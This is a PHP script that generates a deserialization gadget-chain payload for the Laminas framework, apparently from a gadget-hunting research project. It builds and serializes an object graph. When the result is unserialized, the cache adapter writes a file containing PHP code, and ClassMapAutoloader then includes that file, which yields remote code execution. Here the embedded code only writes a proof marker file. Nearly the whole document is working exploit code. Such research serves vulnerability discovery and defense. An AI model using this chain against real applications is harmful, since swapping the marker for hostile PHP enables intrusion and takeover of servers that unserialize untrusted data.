<?php
/**
 * PHP deserialization-chain payload generator
 * project: laminas  chain: rce-include
 * chain: listener 1 `[pool2,'commit']` writes a `*.cache` file containing `<?php … ?>` (the PHP tag is inside the serialized value) -> listener 2 `[Stdlib\ArrayObject,'getIterator']` -> `new ClassMapAutoloader([$pwn]) → include $path` (ClassMapAutoloader.php:200) executes the embedded PHP → exh/tests/rce-inc
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-include.php > payload.ser
 */

namespace Laminas\Cache\Psr\CacheItemPool {
#[\AllowDynamicProperties]
class CacheItemPoolDecorator {
    public $deferred;
    public $clock;
    public $storage;
    public $maximumKeyLength;
}

#[\AllowDynamicProperties]
class CacheItem {
    public $expiration;
    public $clock;
    public $key;
    public $value;
    public $isHit;
}
}

namespace Laminas\Cache\Psr {
#[\AllowDynamicProperties]
class Clock {
    public $timeZone;
}
}

namespace Laminas\Cache\Storage\Adapter {
#[\AllowDynamicProperties]
class Filesystem {
    public $events;
    public $eventHandles;
    public $pluginRegistry;
    public $capabilities;
    public $options;
    public $totalSpace;
    public $lastFileSpecId;
    public $lastFileSpec;
    public $filesystem;
    public $clock;
}

#[\AllowDynamicProperties]
class FilesystemOptions {
    public $__strictMode__;
    public $__prioritizedProperties__;
    public $adapter;
    public $keyPattern;
    public $namespace;
    public $readable;
    public $ttl;
    public $writable;
    public $cacheDir;
    public $clearStatCache;
    public $dirLevel;
    public $dirPermission;
    public $fileLocking;
    public $filePermission;
    public $namespaceSeparator;
    public $noAtime;
    public $noCtime;
    public $umask;
    public $unserializableClasses;
}
}

namespace Laminas\EventManager {
#[\AllowDynamicProperties]
class EventManager {
    public $events;
    public $eventPrototype;
    public $identifiers;
    public $sharedManager;
}

#[\AllowDynamicProperties]
class Event {
    public $name;
    public $target;
    public $params;
    public $stopPropagation;
}
}

namespace Laminas\Cache\Storage {
#[\AllowDynamicProperties]
class Capabilities {
    public $maxKeyLength;
    public $ttlSupported;
    public $namespaceIsPrefix;
    public $supportedDataTypes;
    public $ttlPrecision;
    public $usesRequestTime;
}
}

namespace Laminas\Cache\Storage\Adapter\Filesystem {
#[\AllowDynamicProperties]
class LocalFilesystemInteraction {
}

#[\AllowDynamicProperties]
class Clock {
    public $timeZone;
}
}

namespace Laminas\Stdlib {
#[\AllowDynamicProperties]
class ArrayObject {
    public $storage;
    public $flag;
    public $iteratorClass;
    public $protectedProperties;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/laminas/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        $n += 3; // DateTime/DateTimeImmutable fragment always has 3 property values (date/timezone_type/timezone)
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if ($cn !== 'DateTimeZone' && method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00deferred", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00storage", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00maximumKeyLength"];
$v3 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00expiration", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00key", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00value", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00isHit"];
setp($v3, "expiration", null);
$v5 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v6 = new \DateTimeZone("UTC");
setp($v5, "timeZone", $v6);
setp($v3, "clock", $v5);
setp($v3, "key", "rce-include-outer");
setp($v3, "value", "x");
setp($v3, "isHit", true);
setp($v1, "deferred", ["k" => $v3]);
$v12 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v13 = new \DateTimeZone("UTC");
setp($v12, "timeZone", $v13);
setp($v1, "clock", $v12);
$v16 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem'))->newInstanceWithoutConstructor();
$v16->__props = ["\x00*\x00events", "\x00*\x00eventHandles", "\x00*\x00pluginRegistry", "\x00*\x00capabilities", "\x00*\x00options", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00totalSpace", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpecId", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpec", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00filesystem", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00clock"];
$v17 = (new \ReflectionClass('Laminas\\EventManager\\EventManager'))->newInstanceWithoutConstructor();
$v17->__props = ["\x00*\x00events", "\x00*\x00eventPrototype", "\x00*\x00identifiers", "\x00*\x00sharedManager"];
$v23 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator'))->newInstanceWithoutConstructor();
$v23->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00deferred", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00storage", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00maximumKeyLength"];
$v25 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem'))->newInstanceWithoutConstructor();
$v25->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00expiration", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00key", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00value", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00isHit"];
setp($v25, "expiration", null);
$v27 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v27->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v28 = new \DateTimeZone("UTC");
setp($v27, "timeZone", $v28);
setp($v25, "clock", $v27);
setp($v25, "key", "rce-include-pwn");
setp($v25, "value", "<?php file_put_contents('/data/phpggc-hunt/projects/laminas/exh/proof/rce-include-marker.txt', 'RCE_INCLUDE_OK'); ?>");
setp($v25, "isHit", true);
setp($v23, "deferred", ["k" => $v25]);
$v34 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v34->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v35 = new \DateTimeZone("UTC");
setp($v34, "timeZone", $v35);
setp($v23, "clock", $v34);
$v38 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem'))->newInstanceWithoutConstructor();
$v38->__props = ["\x00*\x00events", "\x00*\x00eventHandles", "\x00*\x00pluginRegistry", "\x00*\x00capabilities", "\x00*\x00options", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00totalSpace", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpecId", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpec", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00filesystem", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00clock"];
$v39 = (new \ReflectionClass('Laminas\\EventManager\\EventManager'))->newInstanceWithoutConstructor();
$v39->__props = ["\x00*\x00events", "\x00*\x00eventPrototype", "\x00*\x00identifiers", "\x00*\x00sharedManager"];
setp($v39, "events", []);
$v41 = (new \ReflectionClass('Laminas\\EventManager\\Event'))->newInstanceWithoutConstructor();
$v41->__props = ["\x00*\x00name", "\x00*\x00target", "\x00*\x00params", "\x00*\x00stopPropagation"];
setp($v41, "name", null);
setp($v41, "target", null);
setp($v41, "params", []);
setp($v41, "stopPropagation", false);
setp($v39, "eventPrototype", $v41);
setp($v39, "identifiers", [0 => "Laminas\\Cache\\Storage\\Adapter\\AbstractAdapter", 1 => "Laminas\\Cache\\Storage\\Adapter\\Filesystem"]);
setp($v39, "sharedManager", null);
setp($v38, "events", $v39);
setp($v38, "eventHandles", []);
setp($v38, "pluginRegistry", null);
$v52 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Capabilities'))->newInstanceWithoutConstructor();
$v52->__props = ["maxKeyLength", "ttlSupported", "namespaceIsPrefix", "supportedDataTypes", "ttlPrecision", "usesRequestTime"];
setp($v52, "maxKeyLength", 249);
setp($v52, "ttlSupported", true);
setp($v52, "namespaceIsPrefix", true);
setp($v52, "supportedDataTypes", ["NULL" => true, "boolean" => true, "integer" => true, "double" => true, "string" => true, "array" => true, "object" => "object", "resource" => false]);
setp($v52, "ttlPrecision", 1);
setp($v52, "usesRequestTime", false);
setp($v38, "capabilities", $v52);
$v67 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\FilesystemOptions'))->newInstanceWithoutConstructor();
$v67->__props = ["\x00*\x00__strictMode__", "\x00*\x00__prioritizedProperties__", "\x00*\x00adapter", "\x00*\x00keyPattern", "\x00*\x00namespace", "\x00*\x00readable", "\x00*\x00ttl", "\x00*\x00writable", "\x00*\x00cacheDir", "\x00*\x00clearStatCache", "\x00*\x00dirLevel", "\x00*\x00dirPermission", "\x00*\x00fileLocking", "\x00*\x00filePermission", "\x00*\x00namespaceSeparator", "\x00*\x00noAtime", "\x00*\x00noCtime", "\x00*\x00umask", "\x00*\x00unserializableClasses"];
setp($v67, "__strictMode__", true);
setp($v67, "__prioritizedProperties__", []);
setp($v67, "adapter", $v38);
setp($v67, "keyPattern", "");
setp($v67, "namespace", "");
setp($v67, "readable", true);
setp($v67, "ttl", 0);
setp($v67, "writable", true);
setp($v67, "cacheDir", "/data/phpggc-hunt/projects/laminas/exh/proof");
setp($v67, "clearStatCache", false);
setp($v67, "dirLevel", 0);
setp($v67, "dirPermission", false);
setp($v67, "fileLocking", true);
setp($v67, "filePermission", false);
setp($v67, "namespaceSeparator", "");
setp($v67, "noAtime", true);
setp($v67, "noCtime", true);
setp($v67, "umask", false);
setp($v67, "unserializableClasses", true);
setp($v38, "options", $v67);
setp($v38, "totalSpace", null);
setp($v38, "lastFileSpecId", "");
setp($v38, "lastFileSpec", "");
$v90 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\LocalFilesystemInteraction'))->newInstanceWithoutConstructor();
$v90->__props = [];
setp($v38, "filesystem", $v90);
$v91 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock'))->newInstanceWithoutConstructor();
$v91->__props = ["\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock\x00timeZone"];
$v92 = new \DateTimeZone("UTC");
setp($v91, "timeZone", $v92);
setp($v38, "clock", $v91);
setp($v23, "storage", $v38);
setp($v23, "maximumKeyLength", 249);
$v100 = (new \ReflectionClass('Laminas\\Stdlib\\ArrayObject'))->newInstanceWithoutConstructor();
$v100->__props = ["storage", "flag", "iteratorClass", "protectedProperties"];
setp($v100, "storage", [0 => "/data/phpggc-hunt/projects/laminas/exh/proof/rce-include-pwn.cache"]);
setp($v100, "flag", 1);
setp($v100, "iteratorClass", "Laminas\\Loader\\ClassMapAutoloader");
setp($v100, "protectedProperties", [0 => "storage", 1 => "flag", 2 => "iteratorClass", 3 => "protectedProperties"]);
setp($v17, "events", ["setItems.pre" => [20 => [0 => [0 => [0 => $v23, 1 => "commit"]]], 10 => [0 => [0 => [0 => $v100, 1 => "getIterator"]]]]]);
$v111 = (new \ReflectionClass('Laminas\\EventManager\\Event'))->newInstanceWithoutConstructor();
$v111->__props = ["\x00*\x00name", "\x00*\x00target", "\x00*\x00params", "\x00*\x00stopPropagation"];
setp($v111, "name", null);
setp($v111, "target", null);
setp($v111, "params", []);
setp($v111, "stopPropagation", false);
setp($v17, "eventPrototype", $v111);
setp($v17, "identifiers", [0 => "Laminas\\Cache\\Storage\\Adapter\\AbstractAdapter", 1 => "Laminas\\Cache\\Storage\\Adapter\\Filesystem"]);
setp($v17, "sharedManager", null);
setp($v16, "events", $v17);
setp($v16, "eventHandles", []);
setp($v16, "pluginRegistry", null);
$v122 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Capabilities'))->newInstanceWithoutConstructor();
$v122->__props = ["maxKeyLength", "ttlSupported", "namespaceIsPrefix", "supportedDataTypes", "ttlPrecision", "usesRequestTime"];
setp($v122, "maxKeyLength", 249);
setp($v122, "ttlSupported", true);
setp($v122, "namespaceIsPrefix", true);
setp($v122, "supportedDataTypes", ["NULL" => true, "boolean" => true, "integer" => true, "double" => true, "string" => true, "array" => true, "object" => "object", "resource" => false]);
setp($v122, "ttlPrecision", 1);
setp($v122, "usesRequestTime", false);
setp($v16, "capabilities", $v122);
$v137 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\FilesystemOptions'))->newInstanceWithoutConstructor();
$v137->__props = ["\x00*\x00__strictMode__", "\x00*\x00__prioritizedProperties__", "\x00*\x00adapter", "\x00*\x00keyPattern", "\x00*\x00namespace", "\x00*\x00readable", "\x00*\x00ttl", "\x00*\x00writable", "\x00*\x00cacheDir", "\x00*\x00clearStatCache", "\x00*\x00dirLevel", "\x00*\x00dirPermission", "\x00*\x00fileLocking", "\x00*\x00filePermission", "\x00*\x00namespaceSeparator", "\x00*\x00noAtime", "\x00*\x00noCtime", "\x00*\x00umask", "\x00*\x00unserializableClasses"];
setp($v137, "__strictMode__", true);
setp($v137, "__prioritizedProperties__", []);
setp($v137, "adapter", $v16);
setp($v137, "keyPattern", "");
setp($v137, "namespace", "");
setp($v137, "readable", true);
setp($v137, "ttl", 0);
setp($v137, "writable", true);
setp($v137, "cacheDir", "/data/phpggc-hunt/projects/laminas/exh/proof");
setp($v137, "clearStatCache", false);
setp($v137, "dirLevel", 0);
setp($v137, "dirPermission", false);
setp($v137, "fileLocking", true);
setp($v137, "filePermission", false);
setp($v137, "namespaceSeparator", "");
setp($v137, "noAtime", true);
setp($v137, "noCtime", true);
setp($v137, "umask", false);
setp($v137, "unserializableClasses", true);
setp($v16, "options", $v137);
setp($v16, "totalSpace", null);
setp($v16, "lastFileSpecId", "");
setp($v16, "lastFileSpec", "");
$v160 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\LocalFilesystemInteraction'))->newInstanceWithoutConstructor();
$v160->__props = [];
setp($v16, "filesystem", $v160);
$v161 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock'))->newInstanceWithoutConstructor();
$v161->__props = ["\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock\x00timeZone"];
$v162 = new \DateTimeZone("UTC");
setp($v161, "timeZone", $v162);
setp($v16, "clock", $v161);
setp($v1, "storage", $v16);
setp($v1, "maximumKeyLength", 249);

echo hunt_ws($v1);
}
